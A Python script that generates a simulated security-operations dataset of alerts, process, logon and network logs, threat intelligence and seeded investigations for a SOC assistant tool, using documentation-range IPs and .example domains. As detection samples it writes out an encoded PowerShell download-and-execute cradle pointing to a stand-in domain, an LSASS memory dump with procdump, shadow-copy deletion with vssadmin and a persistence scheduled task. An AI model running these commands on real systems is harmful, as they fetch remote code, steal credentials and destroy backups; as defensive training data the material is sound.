#!/usr/bin/env python3
"""Generate the simulated SOC dataset used by SOCAssist (deterministic: same output every run).

Safety: every external IP comes from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24) and every domain uses the reserved ".example" TLD, so no real
infrastructure is ever named. Command lines are detection samples only; nothing here executes.

Run:  python data/generate_dataset.py      (writes the *.json files next to this script)
"""
import base64
import json
import random
from pathlib import Path

OUT = Path(__file__).resolve().parent
rng = random.Random(2026)

D1, D2 = "2026-10-01", "2026-10-02"
DAYS = ["2026-09-30", D1]

USERS = [
    ("employee01", "Bilal Ahmed", "Finance", "Accounts Officer"),
    ("employee02", "Hina Raza", "Human Resources", "HR Executive"),
    ("employee03", "Usman Tariq", "Marketing", "Marketing Analyst"),
    ("employee04", "Sana Iqbal", "Sales", "Sales Manager"),
    ("employee05", "Faisal Mehmood", "Engineering", "Software Engineer"),
    ("employee06", "Zainab Shah", "Legal", "Legal Counsel"),
    ("employee07", "Kamran Butt", "Finance", "Financial Analyst"),
    ("employee08", "Maryam Siddiqui", "Operations", "Operations Lead"),
    ("employee09", "Adeel Khan", "Engineering", "QA Engineer"),
    ("employee10", "Rabia Noor", "Marketing", "Designer"),
    ("it.admin", "IT Service Desk", "IT Operations", "Systems Administrator"),
    ("svc-backup", "Backup Service Account", "IT Operations", "Service account"),
    ("contractor01", "Contract Engineer", "Operations", "External contractor"),
]
# hostname, ip, os, role, primary user
HOSTS = [
    ("WIN-PC-01", "10.10.10.11", "Windows 11 Pro", "workstation", "employee06"),
    ("WIN-PC-02", "10.10.10.14", "Windows 11 Pro", "workstation", None),
    ("WIN-PC-03", "10.10.10.19", "Windows 11 Pro", "workstation", "employee02"),
    ("WIN-PC-04", "10.10.10.27", "Windows 11 Pro", "workstation", "employee05"),
    ("WIN-PC-05", "10.10.10.33", "Windows 11 Pro", "workstation", "employee03"),
    ("WIN-PC-06", "10.10.10.39", "Windows 10 Pro", "workstation", None),
    ("WIN-PC-07", "10.10.10.45", "Windows 11", "workstation", "employee01"),
    ("WIN-PC-08", "10.10.10.52", "Windows 11 Pro", "workstation", "employee08"),
    ("WIN-PC-09", "10.10.10.61", "Windows 11 Pro", "workstation", "employee07"),
    ("WIN-PC-10", "10.10.10.66", "Windows 11 Pro", "workstation", "employee10"),
    ("WIN-PC-11", "10.10.10.72", "Windows 11 Pro", "workstation", "employee09"),
    ("WIN-PC-12", "10.10.10.88", "Windows 11 Pro", "workstation", "employee04"),
    ("SRV-DC-01", "10.10.20.5", "Windows Server 2022", "domain controller / DNS", None),
    ("SRV-FILE-01", "10.10.20.10", "Windows Server 2022", "file server", None),
    ("SRV-DEPLOY-01", "10.10.20.25", "Windows Server 2022", "software deployment", None),
    ("SRV-JUMP-01", "10.10.20.40", "Windows Server 2022", "RDP jump host", None),
]
HOST_IP = {h[0]: h[1] for h in HOSTS}
DNS_SERVER = "10.10.20.5"

procs, auth, net, alerts = [], [], [], []
used_pids = set()
base_pid = {}


def pid():
    while True:
        p = rng.randrange(1100, 9800)
        if p not in used_pids:
            used_pids.add(p)
            return p


def P(host, name, pid_, ppid, pname, cmd, user, ts, end=None):
    procs.append({"host": host, "process_name": name, "pid": pid_, "parent_process": pname, "parent_pid": ppid,
                  "command_line": cmd, "user": user, "timestamp": ts, "end_time": end})
    used_pids.add(pid_)


def A(host, user, ip, etype, status, atype, ts, eid, reason=None):
    auth.append({"event_id": eid, "username": user, "source_ip": ip, "host": host, "auth_type": atype,
                 "event_type": etype, "status": status, "failure_reason": reason, "timestamp": ts})


def N(host, src, dst, port, proto, domain, proc, pid_, user, status, nbytes, ts):
    net.append({"host": host, "source_ip": src, "destination_ip": dst, "port": port, "protocol": proto,
                "domain": domain, "process": proc, "pid": pid_, "username": user, "status": status,
                "bytes_out": nbytes, "timestamp": ts})


def AL(aid, title, sev, rule, cat, ts, host, user, src, dst, proc, cmd, eid, source, mitre, desc,
       status="NEW", analyst=None):
    alerts.append({"alert_id": aid, "title": title, "description": desc, "severity": sev, "detection_rule": rule,
                   "category": cat, "timestamp": ts, "source_ip": src, "destination_ip": dst, "host": host,
                   "username": user, "process": proc, "command_line": cmd, "event_id": eid, "log_source": source,
                   "mitre_technique": mitre, "status": status, "assigned_analyst": analyst,
                   "created_at": ts[:17] + f"{min(59, int(ts[17:19]) + 2):02d}", "updated_at": ts[:17] + f"{min(59, int(ts[17:19]) + 2):02d}"})


# ---------------------------------------------------------------- baseline activity (noise) ------------
for hostname, ip, _os, role, user in HOSTS:
    if role != "workstation" or not user:
        continue
    for day in DAYS:
        h, m, s = 8, rng.randrange(5, 45), rng.randrange(0, 59)
        logon = f"{day}T{h:02d}:{m:02d}:{s:02d}"
        A(hostname, user, ip, "LOGON", "SUCCESS", "Interactive", logon, 4624)
        A(hostname, user, ip, "LOGOFF", "SUCCESS", "Interactive", f"{day}T17:{rng.randrange(0, 40):02d}:{rng.randrange(0, 59):02d}", 4634)
        ex = pid()
        base_pid[(hostname, day, "explorer.exe")] = ex
        P(hostname, "explorer.exe", ex, 1020, "userinit.exe", r"C:\Windows\explorer.exe", user, f"{day}T08:{m:02d}:{min(59, s + 8):02d}")
        for name, delta, path in (("chrome.exe", 3, r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
                                  ("outlook.exe", 4, r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE")):
            cp = pid()
            base_pid[(hostname, day, name)] = cp
            P(hostname, name, cp, ex, "explorer.exe", path, user, f"{day}T08:{min(59, m + delta):02d}:{s:02d}")
            if name == "chrome.exe":
                for k, (dst, dom) in enumerate((("192.0.2.10", "cdn.example-static.example"), ("192.0.2.53", "dns.example-resolver.example"))):
                    N(hostname, ip, dst, 443, "TCP", dom, "chrome.exe", cp, user, "ESTABLISHED", rng.randrange(900, 9000),
                      f"{day}T10:{rng.randrange(0, 59):02d}:{rng.randrange(0, 59):02d}")
# developer with legitimate PowerShell use (so PowerShell is not "new" for employee05)
for day in DAYS:
    code = pid()
    P("WIN-PC-04", "code.exe", code, base_pid[("WIN-PC-04", day, "explorer.exe")], "explorer.exe",
      r"C:\Users\employee05\AppData\Local\Programs\Microsoft VS Code\Code.exe", "employee05", f"{day}T09:05:10")
    P("WIN-PC-04", "powershell.exe", pid(), code, "code.exe",
      r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Dev\build\build.ps1", "employee05", f"{day}T11:47:30")
P("WIN-PC-04", "powershell.exe", pid(), None, "code.exe", r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Dev\build\build.ps1",
  "employee05", "2026-09-29T11:47:21")
# software-deployment server: scheduled PowerShell run by the SCCM agent every day
ccm = pid()
P("SRV-DEPLOY-01", "CcmExec.exe", ccm, 700, "services.exe", r"C:\Windows\CCM\CcmExec.exe", "SYSTEM", "2026-09-30T06:00:00")
DEPLOY_CMD = r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Deploy\Scripts\install_agent.ps1"
for day, hhmmss in (("2026-09-30", "05:00:09"), (D1, "05:00:11")):
    pp = pid()
    P("SRV-DEPLOY-01", "powershell.exe", pp, ccm, "CcmExec.exe", DEPLOY_CMD, "it.admin", f"{day}T{hhmmss}")
    N("SRV-DEPLOY-01", HOST_IP["SRV-DEPLOY-01"], "10.10.20.10", 445, "TCP", None, "powershell.exe", pp, "it.admin",
      "ESTABLISHED", 20480, f"{day}T05:00:14")

# ---------------------------------------------------------------- S1: macro -> encoded PowerShell -> C2 --------
H, U, IP = "WIN-PC-07", "employee01", "10.10.10.45"
DECODED = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-check.example/stage2.ps1')"
ENC = base64.b64encode(DECODED.encode("utf-16-le")).decode()
PS_CMD = f"powershell.exe -ExecutionPolicy Bypass -EncodedCommand {ENC}"
C2 = "203.0.113.50"
A(H, U, IP, "LOGON", "SUCCESS", "Interactive", f"{D2}T00:18:32", 4624)
for t in ("00:21:44", "00:21:51", "00:22:03"):
    A(H, U, IP, "FAILED_LOGON", "FAILURE", "Network", f"{D2}T{t}", 4625, "Unknown user name or bad password")
A(H, U, IP, "LOGON", "SUCCESS", "Network", f"{D2}T00:22:11", 4624)
P(H, "explorer.exe", 1840, 1792, "userinit.exe", r"C:\Windows\explorer.exe", U, f"{D2}T00:18:40")
P(H, "winword.exe", 2388, 1840, "explorer.exe",
  r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" "C:\Users\employee01\Downloads\Invoice_Q3_2026.docm"', U, f"{D2}T00:31:20")
P(H, "powershell.exe", 4216, 2388, "winword.exe", PS_CMD, U, f"{D2}T00:31:22")
P(H, "cmd.exe", 5088, 4216, "powershell.exe", "cmd.exe /c whoami /all & hostname", U, f"{D2}T00:31:26")
P(H, "rundll32.exe", 5120, 4216, "powershell.exe", r"rundll32.exe C:\Users\employee01\AppData\Local\Temp\update.dll,Start", U, f"{D2}T00:31:27")
N(H, IP, DNS_SERVER, 53, "UDP", "cdn-update-check.example", "powershell.exe", 4216, U, "RESOLVED", 74, f"{D2}T00:31:22")
for t, p, pi in (("00:31:23", "powershell.exe", 4216), ("00:31:24", "powershell.exe", 4216), ("00:31:30", "rundll32.exe", 5120),
                 ("00:36:25", "rundll32.exe", 5120), ("00:41:26", "rundll32.exe", 5120)):
    N(H, IP, C2, 443, "TCP", "cdn-update-check.example", p, pi, U, "ESTABLISHED", rng.randrange(600, 2400), f"{D2}T{t}")
AL("ALT-1001", "Suspicious PowerShell Activity", "HIGH", "PS-ENC-001: Encoded PowerShell Execution", "Execution",
   f"{D2}T00:31:22", H, U, IP, C2, "powershell.exe", PS_CMD, 4688, "Sysmon", "T1059.001",
   "PowerShell was launched by WINWORD.EXE with an encoded command and execution policy bypass.")
AL("ALT-1002", "Multiple Failed Logins", "MEDIUM", "AUTH-009: Repeated Logon Failures", "Authentication", f"{D2}T00:22:05",
   H, U, IP, None, None, None, 4625, "Windows Security", "T1110", "3 failed logons for employee01 within 20 seconds.")
AL("ALT-1003", "Unusual DNS Request", "LOW", "DNS-014: Rare Domain Lookup", "Network", f"{D2}T00:31:23", H, U, IP, DNS_SERVER,
   "powershell.exe", None, 22, "DNS", "T1071.004", "First-seen domain cdn-update-check.example resolved by powershell.exe.")
AL("ALT-1007", "Credential Dumping Attempt (LSASS Access)", "CRITICAL", "CRED-003: LSASS Memory Access", "Credential Access",
   f"{D2}T01:12:09", "WIN-PC-09", U, IP, None, "procdump64.exe",
   r"procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp", 4688, "Sysmon", "T1003.001",
   "procdump64.exe targeted lsass.exe on WIN-PC-09 in a session originating from 10.10.10.45.")
# S4 lateral movement from WIN-PC-07 -> WIN-PC-09
A("WIN-PC-09", U, IP, "LOGON", "SUCCESS", "Network", f"{D2}T01:05:41", 4624)
P("WIN-PC-09", "psexesvc.exe", 3300, 700, "services.exe", r"C:\Windows\PSEXESVC.exe", U, f"{D2}T01:11:50")
P("WIN-PC-09", "cmd.exe", 3344, 3300, "psexesvc.exe", "cmd.exe", U, f"{D2}T01:12:02")
P("WIN-PC-09", "procdump64.exe", 3410, 3344, "cmd.exe", r"procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp", U, f"{D2}T01:12:09")

# ---------------------------------------------------------------- S2: failed logons then success ---------------
for t in ("07:10:58", "07:11:20", "07:11:41", "07:12:02", "07:12:18", "07:12:30"):
    A("WIN-PC-12", "employee04", "10.10.10.88", "FAILED_LOGON", "FAILURE", "Interactive", f"{D2}T{t}", 4625, "Unknown user name or bad password")
A("WIN-PC-12", "employee04", "10.10.10.88", "LOGON", "SUCCESS", "Interactive", f"{D2}T07:12:38", 4624)
AL("ALT-1005", "Multiple Failed Logins", "MEDIUM", "AUTH-009: Repeated Logon Failures", "Authentication", f"{D2}T07:12:40",
   "WIN-PC-12", "employee04", "10.10.10.88", None, None, None, 4625, "Windows Security", "T1110",
   "6 failed logons for employee04 followed by a successful logon.", status="INVESTIGATING", analyst="analyst1")

# ---------------------------------------------------------------- S3 + S5: malware then shadow-copy deletion -
H3, U3, IP3 = "WIN-PC-03", "employee02", "10.10.10.19"
INV_EXE = r"C:\Users\employee02\Downloads\invoice_scan.exe"
P(H3, "invoice_scan.exe", 6120, base_pid[(H3, D1, "outlook.exe")], "outlook.exe", INV_EXE, U3, f"{D1}T15:40:12")
for t in ("15:40:15", "15:45:16"):
    N(H3, IP3, "198.51.100.77", 8443, "TCP", None, "invoice_scan.exe", 6120, U3, "ESTABLISHED", 512, f"{D1}T{t}")
AL("ALT-1006", "Malware Detected", "CRITICAL", "AV-DET-001: Endpoint Malware Detection", "Malware", f"{D1}T15:40:12", H3, U3,
   IP3, "198.51.100.77", "invoice_scan.exe", INV_EXE, 1116, "Endpoint Protection", "T1204.002",
   r"Endpoint protection detected Win32/Simulated.Trojan.A (test signature) in C:\Users\employee02\Downloads\invoice_scan.exe; quarantine failed.",
   status="ESCALATED", analyst="analyst2")
A("SRV-FILE-01", U3, IP3, "LOGON", "SUCCESS", "Network", f"{D2}T02:01:12", 4624)
P("SRV-FILE-01", "wmiprvse.exe", 2200, 700, "svchost.exe", r"C:\Windows\System32\wbem\WmiPrvSE.exe", "SYSTEM", f"{D1}T06:00:00")
P("SRV-FILE-01", "cmd.exe", 2288, 2200, "wmiprvse.exe", "cmd.exe", U3, f"{D2}T02:03:40")
P("SRV-FILE-01", "vssadmin.exe", 2310, 2288, "cmd.exe", "vssadmin.exe delete shadows /all /quiet", U3, f"{D2}T02:03:51")
AL("ALT-1008", "Shadow Copy Deletion (Ransomware Indicator)", "CRITICAL", "IMP-001: Backup/Shadow Copy Deletion", "Impact",
   f"{D2}T02:03:51", "SRV-FILE-01", U3, IP3, None, "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", 4688,
   "Sysmon", "T1490", "Volume shadow copies were deleted on the file server from a session originating at 10.10.10.19.")

# ---------------------------------------------------------------- S6: scheduled task persistence --------------
SCH = r'schtasks /create /tn "OneDriveSync" /tr "C:\Users\employee03\AppData\Roaming\Sync\onedrivesync.exe" /sc onlogon /rl highest'
exp5 = base_pid[("WIN-PC-05", D1, "explorer.exe")]
P("WIN-PC-05", "cmd.exe", 7012, exp5, "explorer.exe", "cmd.exe", "employee03", f"{D2}T03:21:58")
P("WIN-PC-05", "schtasks.exe", 7040, 7012, "cmd.exe", SCH, "employee03", f"{D2}T03:22:10")
AL("ALT-1009", "Scheduled Task Created in User Path", "MEDIUM", "PER-005: Suspicious Scheduled Task", "Persistence", f"{D2}T03:22:10",
   "WIN-PC-05", "employee03", "10.10.10.33", None, "schtasks.exe", SCH, 4698, "Windows Security", "T1053.005",
   "A logon-triggered task was created pointing to a program in the user's AppData folder.")

# ---------------------------------------------------------------- S10: external RDP brute force ---------------
ATT = "198.51.100.23"
names = ["administrator", "contractor01", "backup", "admin", "helpdesk", "contractor01"]
base = 4 * 3600 + 11 * 60 + 2  # first failure 04:11:02, last 04:14:39
for i in range(14):
    sec = base + int(i * 16.7)
    A("SRV-JUMP-01", names[i % len(names)], ATT, "FAILED_LOGON", "FAILURE", "RemoteInteractive",
      f"{D2}T{sec // 3600:02d}:{sec % 3600 // 60:02d}:{sec % 60:02d}", 4625, "Unknown user name or bad password")
A("SRV-JUMP-01", "contractor01", ATT, "LOGON", "SUCCESS", "RemoteInteractive", f"{D2}T04:14:52", 4624)
N("SRV-JUMP-01", ATT, "10.10.20.40", 3389, "TCP", None, None, None, "contractor01", "ALLOWED", 4096, f"{D2}T04:14:53")
AL("ALT-1010", "RDP Brute Force Followed by Successful Logon", "HIGH", "AUTH-021: External RDP Brute Force", "Authentication",
   f"{D2}T04:15:00", "SRV-JUMP-01", "contractor01", ATT, "10.10.20.40", None, None, 4624, "Windows Security", "T1110",
   "14 failed RDP logons from an external address were followed by a successful logon as contractor01.")

# ---------------------------------------------------------------- S7: legitimate deployment script (FP) -------
dp = pid()
P("SRV-DEPLOY-01", "powershell.exe", dp, ccm, "CcmExec.exe", DEPLOY_CMD, "it.admin", f"{D2}T05:00:12")
N("SRV-DEPLOY-01", HOST_IP["SRV-DEPLOY-01"], "10.10.20.10", 445, "TCP", None, "powershell.exe", dp, "it.admin",
  "ESTABLISHED", 20480, f"{D2}T05:00:14")
AL("ALT-1011", "Suspicious PowerShell Activity", "HIGH", "PS-ENC-001: Encoded PowerShell Execution", "Execution", f"{D2}T05:00:12",
   "SRV-DEPLOY-01", "it.admin", HOST_IP["SRV-DEPLOY-01"], "10.10.20.10", "powershell.exe", DEPLOY_CMD, 4688, "Sysmon",
   "T1059.001", "PowerShell started with ExecutionPolicy Bypass on the deployment server.")

# ---------------------------------------------------------------- S8/S13: low-signal network alerts ----------
N("WIN-PC-11", "10.10.10.72", DNS_SERVER, 53, "UDP", "telemetry.vendor-updates.example", "svchost.exe", 1300, "employee09",
  "RESOLVED", 80, f"{D2}T06:30:00")
AL("ALT-1012", "Unusual DNS Request", "LOW", "DNS-014: Rare Domain Lookup", "Network", f"{D2}T06:30:00", "WIN-PC-11", "employee09",
   "10.10.10.72", DNS_SERVER, None, None, 22, "DNS", "T1071.004", "First-seen domain telemetry.vendor-updates.example resolved.")
UPD = r"C:\Users\employee08\AppData\Local\Temp\updater.exe"
P("WIN-PC-08", "updater.exe", 6600, base_pid[("WIN-PC-08", D1, "explorer.exe")], "explorer.exe", UPD, "employee08", f"{D2}T08:10:02")
N("WIN-PC-08", "10.10.10.52", "198.51.100.77", 8443, "TCP", None, "updater.exe", 6600, "employee08", "ESTABLISHED", 1024, f"{D2}T08:10:05")
AL("ALT-1013", "Suspicious Outbound Connection to Rare Port", "MEDIUM", "NET-021: Uncommon Destination Port", "Network",
   f"{D2}T08:10:05", "WIN-PC-08", "employee08", "10.10.10.52", "198.51.100.77", "updater.exe", UPD, 3, "Sysmon", "T1071.001",
   "updater.exe from the Temp folder connected to an external address on TCP/8443.")

# ---------------------------------------------------------------- history (already worked cases) --------------
N("WIN-PC-01", "10.10.10.11", DNS_SERVER, 53, "UDP", "cdn.vendor-updates.example", "svchost.exe", 1400, "employee06", "RESOLVED", 70, "2026-09-29T09:14:03")
AL("ALT-0951", "Unusual DNS Request", "LOW", "DNS-014: Rare Domain Lookup", "Network", "2026-09-29T09:14:03", "WIN-PC-01", "employee06",
   "10.10.10.11", DNS_SERVER, None, None, 22, "DNS", "T1071.004", "First-seen domain cdn.vendor-updates.example resolved.", status="CLOSED", analyst="analyst1")
for t in ("14:00:10", "14:00:41", "14:01:12", "14:01:33", "14:01:50"):
    A("WIN-PC-08", "employee08", "10.10.10.52", "FAILED_LOGON", "FAILURE", "Interactive", f"2026-09-29T{t}", 4625, "Unknown user name or bad password")
A("WIN-PC-08", "employee08", "10.10.10.52", "LOGON", "SUCCESS", "Interactive", "2026-09-29T14:02:05", 4624)
AL("ALT-0958", "Multiple Failed Logins", "MEDIUM", "AUTH-009: Repeated Logon Failures", "Authentication", "2026-09-29T14:02:11", "WIN-PC-08",
   "employee08", "10.10.10.52", None, None, None, 4625, "Windows Security", "T1110", "5 failed logons for employee08 followed by success.", status="CLOSED", analyst="analyst2")
BUILD = r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Dev\build\build.ps1"
AL("ALT-0962", "Suspicious PowerShell Activity", "HIGH", "PS-ENC-001: Encoded PowerShell Execution", "Execution", "2026-09-30T11:47:30",
   "WIN-PC-04", "employee05", "10.10.10.27", None, "powershell.exe", BUILD, 4688, "Sysmon", "T1059.001",
   "PowerShell started with ExecutionPolicy Bypass by VS Code.", status="CLOSED", analyst="analyst1")
SETUP = r"C:\Users\employee10\Downloads\setup_helper.exe"
P("WIN-PC-10", "setup_helper.exe", 6900, base_pid[("WIN-PC-10", "2026-09-30", "chrome.exe")], "chrome.exe", SETUP, "employee10", "2026-09-30T16:20:44")
AL("ALT-0970", "Malware Detected", "CRITICAL", "AV-DET-001: Endpoint Malware Detection", "Malware", "2026-09-30T16:20:44", "WIN-PC-10",
   "employee10", "10.10.10.66", None, "setup_helper.exe", SETUP, 1116, "Endpoint Protection", "T1204.002",
   r"Endpoint protection detected Win32/Simulated.Adware.B (test signature) in C:\Users\employee10\Downloads\setup_helper.exe.",
   status="RESOLVED", analyst="analyst2")

# ---------------------------------------------------------------- filler alerts (queue noise) -----------------
FILLER = [
    ("Unusual DNS Request", "LOW", "DNS-014: Rare Domain Lookup", "DNS", "Network", 22, "T1071.004"),
    ("Failed Login Attempt", "LOW", "AUTH-004: Single Logon Failure", "Windows Security", "Authentication", 4625, "T1110"),
    ("USB Mass Storage Device Connected", "LOW", "DEV-002: Removable Media", "Sysmon", "Other", 6416, None),
    ("New Service Installed", "MEDIUM", "SVC-007: Service Installation", "Windows Security", "Persistence", 7045, "T1543.003"),
    ("Outbound Connection to Uncommon Port", "MEDIUM", "NET-021: Uncommon Destination Port", "Firewall", "Network", 5156, "T1071.001"),
    ("Office Application Created Executable", "MEDIUM", "EXE-011: Office Dropped File", "Sysmon", "Execution", 11, "T1204.002"),
]
FILL_HOSTS = [("WIN-PC-01", "employee06", "10.10.10.11"), ("WIN-PC-02", "employee06", "10.10.10.14"),
              ("WIN-PC-06", "employee06", "10.10.10.39"), ("WIN-PC-10", "employee10", "10.10.10.66"),
              ("SRV-DC-01", "svc-backup", "10.10.20.5")]
for n in range(14):
    title, sev, rule, src, cat, eid, mitre = FILLER[n % len(FILLER)]
    host, user, ip = FILL_HOSTS[rng.randrange(len(FILL_HOSTS))]
    day = rng.choice(["2026-09-26", "2026-09-27", "2026-09-28", "2026-09-29", "2026-09-30", D1, D2])
    ts = f"{day}T{rng.randrange(0, 24):02d}:{rng.randrange(0, 60):02d}:{rng.randrange(0, 60):02d}"
    assigned = n % 5 == 0
    AL(f"ALT-09{20 + n}", title, sev, rule, cat, ts, host, user, ip, None, None, None, eid, src, mitre,
       f"{title} observed on {host} (simulated background alert).", status="ASSIGNED" if assigned else "NEW",
       analyst=("analyst1" if n % 10 == 0 else "analyst2") if assigned else None)
alerts.sort(key=lambda a: a["alert_id"])

# ---------------------------------------------------------------- threat intelligence -------------------------
TI = [
    ("203.0.113.50", "ip", "malicious", 87, "ZZ", "AS64500", "Example Hosting Ltd (simulated)", 143, 12, "2026-10-01T22:10:00", ["c2", "powershell-stager"]),
    ("198.51.100.23", "ip", "malicious", 96, "ZZ", "AS64501", "Example Transit Co (simulated)", 512, 0, "2026-10-02T03:58:00", ["rdp-bruteforce", "scanner"]),
    ("198.51.100.77", "ip", "suspicious", 42, "ZZ", "AS64502", "Example Cloud VPS (simulated)", 9, 1, "2026-09-28T11:00:00", ["rare-port", "unclassified"]),
    ("192.0.2.10", "ip", "benign", 0, "ZZ", "AS64503", "Example CDN (simulated)", 0, 0, None, ["cdn"]),
    ("192.0.2.53", "ip", "benign", 0, "ZZ", "AS64504", "Example Resolver (simulated)", 0, 0, None, ["public-dns"]),
    ("cdn-update-check.example", "domain", "malicious", 80, None, None, None, 31, 4, "2026-10-01T21:00:00", ["c2-domain", "newly-registered"]),
]

# ---------------------------------------------------------------- seeded investigations -----------------------
INVESTIGATIONS = [
    {"case_id": "INV-2026-000121", "alert_id": "ALT-0951", "analyst": "analyst1", "status": "CLOSED", "verdict": "BENIGN",
     "created_minutes_ago": 5700, "closed_minutes_ago": 5600,
     "findings": "Domain belongs to the endpoint vendor's update CDN; lookup came from the update service. No further activity.",
     "recommended_actions": ["Close as benign"], "action_notes": "",
     "evidence": [("Network", "DNS lookup originated from svchost.exe during a scheduled update window", "LOW")],
     "notes": [("analyst1", "Confirmed with IT: vendor update agent rollout.", 5650)]},
    {"case_id": "INV-2026-000122", "alert_id": "ALT-0958", "analyst": "analyst2", "status": "CLOSED", "verdict": "FALSE_POSITIVE",
     "created_minutes_ago": 400, "closed_minutes_ago": 300,
     "findings": "Five failures were followed by a success from the user's own workstation shortly after a password change. No other hosts or IPs involved.",
     "recommended_actions": ["Close as benign", "Continue monitoring"], "action_notes": "",
     "evidence": [("Authentication", "All failures originated from the user's own host and ended in a success", "MEDIUM")],
     "notes": [("analyst2", "User confirmed they had just changed their password.", 340)]},
    {"case_id": "INV-2026-000123", "alert_id": "ALT-0962", "analyst": "analyst1", "status": "CLOSED", "verdict": "FALSE_POSITIVE",
     "created_minutes_ago": 240, "closed_minutes_ago": 100,
     "findings": "Developer build script launched from VS Code; recurring daily with the same hash. No network activity or encoded payload.",
     "recommended_actions": ["Close as benign"], "action_notes": "Suggest an exception for the build script path.",
     "evidence": [("Process", "ExecutionPolicy Bypass used by a recurring build script", "MEDIUM")],
     "notes": []},
    {"case_id": "INV-2026-000124", "alert_id": "ALT-0970", "analyst": "analyst2", "status": "RESOLVED", "verdict": "TRUE_POSITIVE",
     "created_minutes_ago": 180, "closed_minutes_ago": 40,
     "findings": "Adware installer downloaded by the user was detected and removed by endpoint protection. Host re-scanned clean.",
     "recommended_actions": ["Collect additional logs", "Reset password"], "action_notes": "User briefed on installer sources.",
     "evidence": [("Process", "Endpoint protection reported malware in the Downloads folder", "HIGH")],
     "notes": [("analyst2", "Full scan completed - no persistence found.", 60)]},
    {"case_id": "INV-2026-000125", "alert_id": "ALT-1005", "analyst": "analyst1", "status": "INVESTIGATING", "verdict": "NEEDS_INVESTIGATION",
     "created_minutes_ago": 70, "closed_minutes_ago": None,
     "findings": "", "recommended_actions": ["Collect additional logs"], "action_notes": "",
     "evidence": [("Authentication", "6 failed logons followed by a success from the user's own workstation", "MEDIUM")],
     "notes": [("analyst1", "Waiting for the user to confirm whether they mistyped their password.", 55)]},
    {"case_id": "INV-2026-000126", "alert_id": "ALT-1006", "analyst": "analyst2", "status": "ESCALATED", "verdict": "TRUE_POSITIVE",
     "created_minutes_ago": 600, "closed_minutes_ago": None,
     "findings": "Executable from an e-mail attachment was detected as malware; quarantine failed and the process connected to an external address on TCP/8443. Lateral activity to the file server followed.",
     "recommended_actions": ["Isolate endpoint", "Disable account", "Escalate to Incident Response"], "action_notes": "Contain WIN-PC-03 first; review SRV-FILE-01.",
     "evidence": [("Process", "Endpoint protection reported malware; quarantine failed", "HIGH"),
                  ("Network", "External connection from the detected process on TCP/8443", "MEDIUM")],
     "notes": [("analyst2", "Escalated to IR - see related shadow copy deletion alert.", 30)]},
]


def dump(name, rows):
    (OUT / name).write_text(json.dumps(rows, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")


if __name__ == "__main__":
    dump("users.json", [{"username": u, "full_name": n, "department": d, "title": t, "email": f"{u}@corp.example", "status": "active"}
                        for u, n, d, t in USERS])
    sec = {"WIN-PC-05": {"edr": "active", "antivirus": "enabled", "firewall": "enabled", "patch_level": "3 weeks behind"},
           "WIN-PC-03": {"edr": "active", "antivirus": "enabled (definitions 2 days old)", "firewall": "enabled", "patch_level": "up to date"}}
    dump("hosts.json", [{"hostname": h, "ip_address": ip, "operating_system": o, "role": r, "status": "online",
                         "last_seen": "2026-10-02T09:00:00", "logged_in_user": u,
                         "security_status": sec.get(h, {"edr": "active", "antivirus": "enabled", "firewall": "enabled", "patch_level": "up to date"})}
                        for h, ip, o, r, u in HOSTS])
    dump("alerts.json", alerts)
    dump("processes.json", sorted(procs, key=lambda p: (p["host"], p["timestamp"])))
    dump("authentication.json", sorted(auth, key=lambda e: e["timestamp"]))
    dump("network_events.json", sorted(net, key=lambda e: e["timestamp"]))
    dump("threat_intelligence.json", [{"indicator": i, "indicator_type": t, "reputation": rep, "confidence": c, "country": co,
                                       "asn": asn, "isp": isp, "abuse_reports": ab, "malware_reports": mw,
                                       "last_reported": lr, "labels": lb, "source": "local"}
                                      for i, t, rep, c, co, asn, isp, ab, mw, lr, lb in TI])
    dump("investigations.json", INVESTIGATIONS)
    print(f"alerts={len(alerts)} processes={len(procs)} auth={len(auth)} network={len(net)} users={len(USERS)} hosts={len(HOSTS)}")
